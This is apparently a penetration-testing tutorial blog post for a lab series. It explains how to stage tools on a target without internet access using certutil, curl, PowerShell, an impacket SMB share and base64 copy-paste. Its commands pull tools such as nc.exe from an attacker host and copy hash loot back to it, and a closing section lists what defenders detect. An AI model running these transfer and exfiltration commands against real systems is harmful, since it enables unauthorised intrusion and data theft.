---
layout: post
title:  "Moving files to a target with no internet"
description: "Getting tools onto a box that cannot reach the internet: certutil, an SMB share with impacket-smbserver, curl, and base64 copy-paste when all else fails."
date:   2025-08-12 09:00:00 +0000
categories: tutorials
tags: [file transfer, oscp]
---

You have a shell, you need `winPEAS` or a static `nmap` on the target, and the box cannot reach the internet. This is the norm, not the exception — internal hosts are firewalled outbound. The trick is to serve the file *from your own machine*, which the target usually can reach, and to keep a couple of fallbacks for when it cannot reach you on any normal port either. Same lab as the rest of this series: your box is `10.10.14.5`, the target is somewhere behind a pivot.

## curl or wget: the Linux default

Serve the file from your box with a throwaway HTTP server:

```
kali$ python3 -m http.server 80
```

Pull it on the target:

```
victim$ curl http://10.10.14.5/linpeas.sh -o /tmp/linpeas.sh
victim$ wget http://10.10.14.5/linpeas.sh -O /tmp/linpeas.sh
```

If `/tmp` is mounted `noexec`, download to somewhere you *can* execute from, or run scripts via their interpreter (`bash /tmp/linpeas.sh`) which sidesteps `noexec` for shell scripts. To go the other way — exfiltrating loot — have the target POST to a listener, or use one of the methods below in reverse.

## certutil: the Windows classic

Windows has no `curl` on older builds, but it has `certutil.exe`, a signed Microsoft binary that will happily download a file. It is a living-off-the-land favourite precisely because it is already trusted:

```
C:\> certutil.exe -urlcache -split -f http://10.10.14.5/winpeas.exe C:\Windows\Temp\wp.exe
```

Modern Windows 10/11 and Server 2019+ *do* ship `curl.exe`, so try that first — it is less watched than `certutil`:

```
C:\> curl.exe http://10.10.14.5/nc.exe -o C:\Windows\Temp\nc.exe
```

PowerShell is the other staple, though AMSI and logging watch it closely:

```
C:\> powershell -c "Invoke-WebRequest http://10.10.14.5/wp.exe -OutFile C:\Windows\Temp\wp.exe"
```

## SMB: the one that works on locked-down Windows

Sometimes outbound HTTP is blocked but SMB (445) is open internally — and SMB lets you both read and write, which HTTP does not. Impacket's `smbserver.py` stands up a share in one line. **Require a username and password**: modern Windows refuses guest/anonymous SMB by default, so an unauthenticated share simply will not mount.

On your box:

```
kali$ impacket-smbserver share /tmp/share -smb2support -username lab -password lab123
```

On the target, mount it and copy both directions:

```
C:\> net use \\10.10.14.5\share /user:lab lab123
C:\> copy \\10.10.14.5\share\winpeas.exe C:\Windows\Temp\wp.exe
C:\> copy C:\loot\hashes.txt \\10.10.14.5\share\
```

From a Linux pivot the same share works with `smbclient`, and a quick checksum on both ends proves the transfer was clean — worth doing for binaries, where one truncated byte wastes an hour:

```
victim$ smbclient //10.10.14.5/share -U lab%lab123 -m SMB3 -c 'get winpeas.exe; put hashes.txt loot.txt'
victim$ sha256sum winpeas.exe
c17797d5...  winpeas.exe          # matches the copy on your box
```

`-smb2support` matters — without it, anything newer than Windows XP refuses to talk to the share.

## base64: when nothing will connect

Occasionally the target can reach you on *no* port: egress is fully locked and SMB is filtered too. As long as you have a shell, you can carry a small file **through the shell itself** by encoding it to text, pasting it, and decoding on the far side. It is slow and only sane for small things — a compiled exploit, a key, a short script — but it never fails for lack of a network path.

On your box, turn the file into one line of base64:

```
kali$ base64 -w0 exploit.elf
f0VMRgIBAQAAAAAAAAAAAAMAPgABAAAA...
```

Paste that into the shell and decode it back to bytes:

```
victim$ echo 'f0VMRgIBAQAAAAAAAAAAAAMAPgABAAAA...' | base64 -d > /tmp/exploit.elf
```

It round-trips exactly — decode-then-compare is identical to the original:

```
kali$ base64 -w0 exploit.elf | base64 -d | cmp - exploit.elf && echo same
same
```

On Windows, PowerShell does the decode:

```
C:\> powershell -c "[IO.File]::WriteAllBytes('C:\Windows\Temp\x.exe',[Convert]::FromBase64String('TVqQAAM...'))"
```

Keep base64 for files measured in kilobytes. For anything larger, fix the network path — a reverse SMB mount or a tunnelled HTTP server is worth the extra few minutes.

## Which to reach for

| Situation | Method |
|-----------|--------|
| Linux target, can reach you | `python3 -m http.server` + `curl`/`wget` |
| Windows, HTTP out allowed | `curl.exe`, else `certutil -urlcache` |
| Windows, only SMB open; or you need to write back | `impacket-smbserver` with auth + `net use` |
| Nothing connects, small file, you have a shell | `base64` copy-paste |

Always verify binaries with a checksum, serve from a directory that holds *only* what you mean to share, and tear the server down afterwards — a `python3 -m http.server` left running with your toolkit in it is a gift to the next person on the box.

## What defenders see

`certutil` downloading an executable, `net use` to an external IP, and `base64 -d` writing a binary are all high-signal on an endpoint — `certutil -urlcache` in particular is a well-known LOLBin pattern. SMB to an address outside the environment, and a workstation serving HTTP, stand out on the network. The durable control is the same one that breaks reverse shells and tunnels: egress filtering that only permits known destinations, plus application allow-listing so a freshly dropped binary will not run even once it lands.
